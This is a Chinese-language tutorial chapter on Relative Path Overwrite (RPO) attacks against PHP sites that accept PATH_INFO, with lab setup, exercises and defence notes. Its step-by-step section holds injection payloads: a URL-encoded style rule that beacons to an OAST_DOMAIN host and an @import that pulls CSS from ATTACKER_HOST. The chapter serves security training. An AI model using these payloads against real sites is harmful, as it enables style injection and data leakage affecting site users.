RPO 相对路径覆盖
========================================

本节导学
----------------------------------------
- 学完能做到：识别出"服务器与浏览器对同一个 URL 理解不一致"的站点，把页面里正常存在的相对引用变成可控内容的加载点，进而注入 CSS 或脚本。
- 前置知识：相对路径解析规则（见本节速查）、PATH_INFO 风格路由（见 ``vuln/middleware/apache``）、CSS 注入的读数据手法（见 ``xss/trick/cssi``）。
- 在真实工作中的位置：RPO 是少数"不靠注入点也能造成注入"的路径，常见于老框架（CodeIgniter、ThinkPHP、大量 PHP 自研站点）。它也是判断"缓存与路径规范化是否可靠"的入口。

原理
----------------------------------------
同一个 URL，服务器和浏览器按不同规则理解。

服务器看路径：``/index.php/foo/bar/`` 里 ``index.php`` 是脚本，后面是 PATH_INFO，交给该脚本处理。
浏览器看路径：最后一段是目录，页面内相对引用（不带前导斜杠的 ``css/style.css``）以这个目录为基准拼。

两边都"对"，拼出来的第二个请求却指向了 ``/index.php/foo/bar/css/style.css``——服务器仍然执行 ``index.php``，并把它的输出（也就是这个页面本身）当作 CSS 返回给浏览器。

类比：你在 12 楼按"上一层"的按钮，电梯上到 13 楼；物业的系统认为"上一层"是 14 楼。同一个指令，两套规则，结果错位。RPO 就是利用这个错位。

因果链：

1. 站点接受 PATH_INFO，``/index.php/任意/路径/`` 都返回同一个页面。
2. 页面里的样式与脚本用相对路径引用，浏览器按当前目录解析。
3. 攻击者让受害者访问 URL 带上一段可控内容，并以 ``/`` 结尾。
4. 浏览器请求 ``<可控内容>/style.css``，服务器仍执行 ``index.php``，把页面 HTML（含攻击者可控的 CSS 片段）当作样式表返回。
5. 浏览器按 CSS 解析这段"样式表"，攻击者注入的规则生效。

一句话判据：PATH_INFO 可用 + 页面有相对引用 + URL 以斜杠结尾，三条件同时满足才有戏。

分类与判断
----------------------------------------
按最终加载的资源类型分三类，判据是"你想让浏览器把它当成什么"：

- CSS 型：把页面当样式表解析。判据是页面里存在 ``<link rel=stylesheet href="相对路径">`` 且浏览器不严格校验 ``Content-Type``。
- JS 型：把页面当脚本解析。判据是页面里有相对路径的 ``<script src="...">``，且响应带 ``X-Content-Type-Options: nosniff`` 时基本不可行。
- 内容型：把页面当图片、字体加载，用于存在性探测。判据是相对路径的 ``<img>``、``@font-face``。

按注入内容来源分两类：URL 里可控（``?q=``、PATH_INFO 段），或页面本身的固定内容（只能借结构，不能注入）。

前置知识速查
----------------------------------------
相对路径的解析基准，用三条示例固定下来：

::

    当前 URL: http://TARGET/a/b/page.html
    相对引用 css/x.css   → http://TARGET/a/b/css/x.css
    相对引用 ../x.css    → http://TARGET/a/x.css
    相对引用 /x.css      → http://TARGET/x.css

末尾斜杠改变基准目录，这是 RPO 的支点：

::

    http://TARGET/a/b/page.html   → 基准是 /a/b/
    http://TARGET/a/b/page.html/  → 基准是 /a/b/page.html/

PATH_INFO 的识别方法：在任意路径后追加一段不存在的路径，看是否仍返回同一页面：

::

    curl -s -o /dev/null -w "%{http_code}\n" http://TARGET/index.php/aaa/bbb/
    应看到：200，且响应体与首页一致

环境准备
----------------------------------------
搭一个支持 PATH_INFO 的 PHP 站点，Apache 默认配置即可：

::

    docker run -d --name rpo-lab -p PORT:80 php:8-apache
    # 站点根目录放 index.php，输出一个相对引用的样式表与可控参数

分步实操
----------------------------------------
Step 1：找 PATH_INFO 入口
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：确认站点接受"脚本名 + 多余路径段"的访问方式。

::

    curl -s -o /dev/null -w "%{http_code}\n" http://TARGET/index.php/zzz/
    应看到：200；把路径换成 /index.php/zzz/yyy/ 仍是 200

怎么判读：200 且响应与首页一致，说明 PATH_INFO 生效。返回 404 说明路由不认这种形态，这条路不通。老框架常把 ``/index.php/controller/action`` 作为默认形态。

Step 2：观察页面里的相对引用
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：列出页面中所有不带前导斜杠的资源引用，它们是 RPO 的落点。

::

    curl -s http://TARGET/index.php | grep -oE '(href|src)="[^"/][^"]*"'
    应看到：href="style.css"、src="js/app.js" 一类不带 / 的引用

怎么判读：全是绝对路径（以 ``/`` 或 ``http`` 开头）时，浏览器不会按当前目录解析，RPO 不成立。

Step 3：构造带尾斜杠的 URL
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：让浏览器的解析基准落在"脚本名当作目录"的位置。

::

    访问 http://TARGET/index.php/AAABBB/
    在 DevTools 的 Network 面板看样式表请求
    应看到：请求地址变成 http://TARGET/index.php/AAABBB/style.css

怎么判读：请求路径里出现了你拼的路径段，说明基准已经错位。服务器对这条请求仍执行 ``index.php``，返回的是页面 HTML。

Step 4：确认服务器把该请求交给脚本
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：验证"样式表请求"拿到的其实是页面本身。

::

    curl -s http://TARGET/index.php/AAABBB/style.css | head -5
    应看到：返回的是 index.php 的 HTML，不是 CSS；响应头 Content-Type 多为 text/html

怎么判读：返回 HTML 说明路径错位成立。此时浏览器把 HTML 当 CSS 解析，只有能被 CSS 解析器接受的部分会生效——这正是攻击者要利用的地方。

Step 5：让可控内容进入被当作样式的响应
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把 CSS 规则注入到页面输出里，让它随"样式表"一起被解析。

::

    http://TARGET/index.php/%3Cstyle%3Ebody%7Bbackground:url(http://OAST_DOMAIN/hit)%7D%3C/style%3E/
    应看到：OAST_DOMAIN 收到 /hit 请求

怎么判读：请求到达说明"页面内容被当作样式表解析"这条链闭合。参数被过滤时，换别的落地形式：把规则藏在 HTML 注释里（``<!--`` 内部内容在 CSS 里会被当作文本，需配合闭合技巧）、或利用页面已有的可控片段。

Step 6：用 import 串联更长的内容
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：一次注入放不下完整规则时，用 ``@import`` 引外部样式，把主体放到攻击者服务器。

::

    <style>@import 'http://ATTACKER_HOST/x.css';</style>
    应看到：浏览器加载 x.css，其中定义的规则作用到目标页面

怎么判读：``@import`` 需要出现在样式表开头；放在 RPO 场景里时，它往往是页面可控区的第一段内容。被 CSP 的 ``style-src`` 限制时这条路会被拦，先看响应头。

Step 7：判断浏览器是否还接受
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：确认目标浏览器对 ``Content-Type`` 的宽松程度，这决定 RPO 是否可用。

::

    # Chrome 在标准模式下要求样式表为 text/css，除非页面处于 quirks 模式
    # 打开页面查看 document.compatMode
    应看到：CSS1Compat 表示标准模式，BackCompat 表示 quirks 模式

怎么判读：标准模式下 Chrome 会拒绝 ``text/html`` 的样式表；quirks 模式（缺少 DOCTYPE）下更宽松。Firefox 与老版本 IE 的宽松度不同，报告里要写清浏览器与版本。

验证与判读
----------------------------------------
成功判据三条：PATH_INFO 可用且返回同一页面；相对引用确实按错位后的目录解析；可控内容被浏览器当作样式或脚本解析并生效（带外收到请求，或页面样式发生变化）。

失败时先查三件事：页面里的引用是不是全是绝对路径；URL 是否以 ``/`` 结尾（不结尾时浏览器把最后一段当文件名，基准不会错位）；``Content-Type`` 与 ``nosniff`` 是否让浏览器拒绝解析。

常见坑
----------------------------------------
- 忘记尾斜杠。没有结尾的 ``/``，浏览器基准不同，整条链不成立。
- 只看响应体不看请求路径。判断依据是 Network 面板里实际请求的 URL。
- 忽略 quirks 模式。同一段 payload 在标准模式下不生效，常常只是 DOCTYPE 的差别。
- 把 RPO 当成任意文件读取。它读的是"本页面的输出"，不是文件系统。
- 忘了 CSP。``style-src`` 与 ``script-src`` 收紧后，这条路基本关闭。

练习
----------------------------------------
1. 在本地 PHP 站点上，用 PATH_INFO 让 ``style.css`` 的请求返回首页，并在 Network 面板里指出解析基准。
2. 写一条能通过 RPO 生效的 CSS 规则，用带外请求证明它被执行。
3. 判断一个页面是否满足 RPO 的三个条件，逐条给出验证命令。
4. 综合题：目标页面使用相对路径引用脚本、开启 PATH_INFO、并带 ``X-Content-Type-Options: nosniff``。判断 RPO 是否可行，若不可行说明是哪个条件被破坏。

小结
----------------------------------------
RPO 利用服务器与浏览器对 URL 的解析差异；三条件是 PATH_INFO、相对引用、尾斜杠；落点通常是 CSS，脚本型受 ``nosniff`` 限制。

参考链接
----------------------------------------
- `RPO: Relative Path Overwrite <http://www.thespanner.co.uk/2014/03/21/rpo/>`_
- `MDN: URL 与相对路径解析 <https://developer.mozilla.org/en-US/docs/Web/API/URL>`_
- `PortSwigger: Path traversal <https://portswigger.net/web-security/file-path-traversal>`_